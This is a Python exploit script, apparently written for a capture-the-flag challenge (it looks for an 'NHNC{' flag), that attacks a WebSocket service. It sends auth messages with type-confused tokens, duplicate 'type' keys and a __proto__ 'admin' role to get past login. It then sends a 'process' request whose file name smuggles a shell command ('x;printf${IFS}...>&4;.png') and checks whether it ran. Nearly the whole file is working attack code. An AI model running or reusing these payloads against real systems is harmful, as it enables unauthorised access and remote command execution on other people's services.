#!/usr/bin/env python3
import argparse
import base64
import json
import os
import socket
import struct
import time
import urllib.parse


def ws_frame(payload):
    data = payload.encode()
    key = os.urandom(4)
    if len(data) < 126:
        hdr = b"\x81" + bytes([0x80 | len(data)])
    else:
        hdr = b"\x81" + bytes([0x80 | 126]) + struct.pack("!H", len(data))
    return hdr + key + bytes(b ^ key[i % 4] for i, b in enumerate(data))


def recv_frame(sock, timeout=2):
    sock.settimeout(timeout)
    try:
        h = sock.recv(2)
        if len(h) < 2:
            return None
        b1, b2 = h
        n = b2 & 0x7F
        if n == 126:
            n = struct.unpack("!H", sock.recv(2))[0]
        elif n == 127:
            n = struct.unpack("!Q", sock.recv(8))[0]
        mask = sock.recv(4) if (b2 & 0x80) else b""
        data = b""
        while len(data) < n:
            chunk = sock.recv(n - len(data))
            if not chunk:
                break
            data += chunk
        if mask:
            data = bytes(b ^ mask[i % 4] for i, b in enumerate(data))
        return {"opcode": b1, "payload": data.decode("utf-8", "replace")}
    except Exception as e:
        return {"error": type(e).__name__, "message": str(e)}


def connect(base):
    u = urllib.parse.urlparse(base)
    port = u.port or 80
    sock = socket.create_connection((u.hostname, port), timeout=5)
    key = base64.b64encode(os.urandom(16)).decode()
    req = (
        f"GET /ws HTTP/1.1\r\n"
        f"Host: {u.hostname}:{port}\r\n"
        "Upgrade: websocket\r\n"
        "Connection: Upgrade\r\n"
        f"Sec-WebSocket-Key: {key}\r\n"
        "Sec-WebSocket-Version: 13\r\n"
        "User-Agent: codex-ws-type-sequence/1.0\r\n"
        "\r\n"
    )
    sock.sendall(req.encode())
    hs = b""
    sock.settimeout(5)
    while b"\r\n\r\n" not in hs and len(hs) < 8192:
        hs += sock.recv(1024)
    return sock, hs.decode("iso-8859-1", "replace")


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--base", required=True)
    ap.add_argument("--out", default="live_ws_type_sequence_probe.json")
    args = ap.parse_args()
    nonce = "WST" + os.urandom(4).hex()
    process = json.dumps({"type": "process", "name": f"x;printf${{IFS}}{nonce}>&4;.png"}, separators=(",", ":"))
    cases = [
        ("token_null_then_process", [json.dumps({"type": "auth", "token": None}, separators=(",", ":")), process]),
        ("token_object_then_process", [json.dumps({"type": "auth", "token": {"username": "whale", "role": "admin"}}, separators=(",", ":")), process]),
        ("token_array_then_process", [json.dumps({"type": "auth", "token": ["whale", "admin"]}, separators=(",", ":")), process]),
        ("token_number_then_process", [json.dumps({"type": "auth", "token": 0}, separators=(",", ":")), process]),
        ("token_bool_then_process", [json.dumps({"type": "auth", "token": True}, separators=(",", ":")), process]),
        ("auth_with_process_fields", [json.dumps({"type": "auth", "token": "", "name": f"x;printf${{IFS}}{nonce}>&4;.png", "username": "whale", "role": "admin"}, separators=(",", ":")), process]),
        ("duplicate_type_auth_last", [f'{{"type":"process","name":"x;printf${{IFS}}{nonce}>&4;.png","type":"auth","token":""}}', process]),
        ("duplicate_type_process_last", [f'{{"type":"auth","token":"","type":"process","name":"x;printf${{IFS}}{nonce}>&4;.png"}}']),
        ("array_message", [json.dumps([{"type": "auth", "token": ""}, {"type": "process", "name": f"x;printf${{IFS}}{nonce}>&4;.png"}], separators=(",", ":"))]),
        ("proto_role_then_process", [json.dumps({"type": "auth", "token": "", "__proto__": {"username": "whale", "role": "admin"}}, separators=(",", ":")), process]),
        ("process_type_object", [json.dumps({"type": {"toString": "process"}, "name": f"x;printf${{IFS}}{nonce}>&4;.png", "username": "whale", "role": "admin"}, separators=(",", ":"))]),
    ]
    transcript = []
    for name, wires in cases:
        rec = {"case": name, "send": wires, "frames": []}
        try:
            sock, hs = connect(args.base)
            rec["handshake"] = hs
            for wire in wires:
                sock.sendall(ws_frame(wire))
                rec["frames"].append({"direction": "send", "payload": wire})
                time.sleep(0.15)
                for _ in range(3):
                    fr = recv_frame(sock, timeout=0.8)
                    rec["frames"].append({"direction": "recv", "frame": fr})
                    if not fr or fr.get("error") == "TimeoutError":
                        break
                    if nonce in fr.get("payload", "") or "NHNC{" in fr.get("payload", ""):
                        break
            sock.close()
        except Exception as e:
            rec["error"] = type(e).__name__
            rec["message"] = str(e)
        transcript.append(rec)
        flat = " | ".join(str(x.get("frame", x.get("payload", ""))) for x in rec["frames"] if x.get("direction") == "recv")
        print(name, "=>", flat[:500])
    with open(args.out, "w", encoding="utf-8") as f:
        json.dump({"base": args.base, "nonce": nonce, "transcript": transcript}, f, indent=2, sort_keys=True)
    print("nonce", nonce)


if __name__ == "__main__":
    main()
